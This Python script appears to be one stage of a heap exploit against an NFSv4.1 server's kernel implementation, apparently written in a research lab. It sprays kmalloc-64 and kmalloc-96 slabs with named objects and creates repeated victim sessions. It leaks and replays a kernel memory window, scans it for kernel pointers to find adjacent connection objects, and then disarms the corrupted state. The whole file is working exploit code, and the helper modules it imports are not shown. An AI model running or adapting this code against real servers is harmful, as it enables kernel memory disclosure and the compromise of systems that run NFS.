#!/usr/bin/env python3
"""multicamp: several victim sessions on ONE client (no extra EXCHANGE_ID
clients), each classified from the wire leak.  Tests whether retrying victims
inside a single boot reaches a page+1 that is a kmalloc-64 conn page.

Env: MC_NV (victims), MC_FIX (names sprayed once before the first victim),
MC_NCONN (BIND_CONN conns per victim, default 64).
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
NV = int(os.environ.get("MC_NV", "6"))
FIX = int(os.environ.get("MC_FIX", "2600"))
NCONN = int(os.environ.get("MC_NCONN", "64"))
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_KC", "0")
os.environ["SAC"] = os.environ.get("MC_SAC", "1")
os.environ["GUARD"] = os.environ.get("MC_GUARD", "1")
os.environ["TF_SPRAY"] = "1"
os.environ["TF_NCONN"] = str(NCONN)
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import e1_tmpbuf as E      # noqa: E402
import tf2_chain as TC     # noqa: E402


def classify(page1):
    conns = 0
    nexts = 0
    canon = 0
    cbase = {}
    for o in range(0, len(page1) - 0x40 + 1, 0x40):
        cb = struct.unpack_from("<Q", page1, o + 0x28)[0]
        if 0xFFFFFFFFC0000000 <= cb < 0xFFFFFFFFD0000000:
            conns += 1
        w0 = struct.unpack_from("<Q", page1, o)[0]
        if 0xFFFF800000000000 <= w0 < 0xFFFFFF0000000000:
            nexts += 1
    for i in range(0, len(page1) - 8, 8):
        v = struct.unpack_from("<Q", page1, i)[0]
        if 0xFFFF800000000000 <= v < 0xFFFFFF0000000000:
            canon += 1
            off = v & 0xFFF
            if off % 0x40 == 0:
                cbase[v - off] = cbase.get(v - off, 0) + 1
    top = sorted(cbase.items(), key=lambda kv: -kv[1])[:2]
    return dict(conns=conns, nexts=nexts, canon=canon,
                nz=sum(1 for b in page1 if b),
                cbase=[(hex(b), n) for b, n in top])


def main():
    ch = T._new_chain()
    ch.fill96(why="mc")
    print("[mc] slab96=%r" % (TC.slabinfo().get("kmalloc-96"),), flush=True)
    if FIX:
        _s, made = E.spray_names(ch, FIX, tag=0x4D430000, sock=ch.cn)
        print("[mc] names %d slab64=%r" %
              (made, TC.slabinfo().get("kmalloc-64")), flush=True)
    hits = 0
    for k in range(NV):
        sid = T.build_victim(ch, None, index=96 + k)
        off, _b, info = T.wire_map(ch, sid)
        if not off:
            print("[mc] %d NO WIRE MAP %r" % (k, info), flush=True)
            break
        ch.map_offsets(sid, off)
        idx = {o: i for i, o in off.items()}
        w, t = idx.get(0xF00), idx.get(0xF60)
        if w is None or t is None:
            print("[mc] %d no anchor pair" % k, flush=True)
            break
        ch.arm_candidate(sid, w)
        try:
            blob, full = T.replay_window(ch, sid, t, label="mcwin")
        except Exception as exc:                         # noqa: BLE001
            print("[mc] %d replay EXC %r" % (k, exc), flush=True)
            break
        page1 = blob[0x1000 - (0xF60 + 0x47):]
        c = classify(page1)
        if c["conns"]:
            hits += 1
        print("[mc] victim %d RESULT %s" % (k, c), flush=True)
        try:
            T.store_sweep(ch, sid, w, Z.build_disarm(), "disarm", 1)
        except Exception:                                # noqa: BLE001
            pass
    print("[mc] SUMMARY hits=%d/%d" % (hits, NV), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
